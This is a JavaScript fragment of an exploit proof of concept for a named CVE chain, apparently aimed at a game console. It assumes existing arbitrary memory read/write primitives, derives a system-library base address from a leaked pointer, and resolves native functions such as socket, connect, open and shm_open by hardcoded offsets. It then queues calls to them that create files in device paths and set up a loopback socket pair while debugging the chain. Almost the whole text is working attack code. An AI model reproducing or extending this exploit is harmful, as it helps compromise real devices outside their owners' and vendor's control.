// Isolate the non-sendfile part of the CVE-2026-127748 chain.
// socket=5, cli=6 (created SOCK_NONBLOCK so connect cannot block), file=7.
// No sendfile: if this returns, the file/TCP setup is fine and sendfile is
// the remaining suspect.
const P51_PORT = 0x9c51;

function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const fill = (p, n, seed) => { for (let i = 0; i < n; i++) write8(p + i, (i + seed) & 0xff); };
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };

  const SIZE = 0x2000;
  const pattern = malloc(SIZE); fill(pattern, SIZE, 0x41);
  const before = malloc(0x1000);
  const after = malloc(0x1000);
  const sa = malloc(16);
  write8(sa + 0, 16); write8(sa + 1, 2);
  write8(sa + 2, (P51_PORT >> 8) & 0xff); write8(sa + 3, P51_PORT & 0xff);
  write32(sa + 4, 0x0100007f);
  const ts = malloc(16); write64(ts, 0); write64(ts + 8, 100000000);

  const socket    = S(0x1bb10);
  const connect   = S(0x1cbe0);
  const bind      = S(0x1d210);
  const listen    = S(0x1b710);
  const fcntl     = S(0x1c3e0);
  const open      = S(0x1bed0);
  const read      = S(0x1b8d0);
  const write     = S(0x1b830);
  const lseek     = S(0x1cf50);
  const ftruncate = S(0x1b9f0);
  const shm_open  = S(0x1d9d0);
  const nanosleep = S(0x1d150);

  const fileCalls = [
    { address: shm_open, args: [str('/glbrk51'), 0x202, 0x180], tag: 'shm_open' },
    { address: open, args: [str('/tmp/glbrk51.bin'), 0x602, 0x180], tag: 'open_tmp' },
    { address: open, args: [str('/dev/shm/glbrk51.bin'), 0x602, 0x180], tag: 'open_dshm' },
    { address: open, args: [str('/data/glbrk51.bin'), 0x602, 0x180], tag: 'open_data' },
    { address: open, args: [str('/user/glbrk51.bin'), 0x602, 0x180], tag: 'open_user' },
    { address: open, args: [str('/download0/glbrk51.bin'), 0x602, 0x180], tag: 'open_dl' },
  ];

  globalThis.PROBE_OUTPUTS = [
    { tag: 'before', addr: before, length: 64 },
    { tag: 'after', addr: after, length: 64 },
  ];

  return [
    { address: socket, args: [2, 1, 0], tag: 'socket_srv' },
    { address: socket, args: [2, 0x20000001, 0], tag: 'socket_cli_nb' }, // SOCK_STREAM|SOCK_NONBLOCK
    ...fileCalls,
    { address: ftruncate, args: [7, SIZE], tag: 'ftruncate' },
    { address: write, args: [7, pattern, SIZE], tag: 'write_pat' },
    { address: lseek, args: [7, 0, 0], tag: 'lseek0' },
    { address: fcntl, args: [7, 4, 4], tag: 'fcntl7_nb' },
    { address: read, args: [7, before, 0x1000], tag: 'read_before' },
    { address: bind, args: [5, sa, 16], tag: 'bind' },
    { address: listen, args: [5, 1], tag: 'listen' },
    { address: fcntl, args: [5, 4, 4], tag: 'fcntl5_nb' },
    { address: connect, args: [6, sa, 16], tag: 'connect_nb' },
    { address: nanosleep, args: [ts, 0], tag: 'sleep_100ms' },
    { address: lseek, args: [7, 0, 0], tag: 'lseek1' },
    { address: read, args: [7, after, 0x1000], tag: 'read_after' },
  ];
}
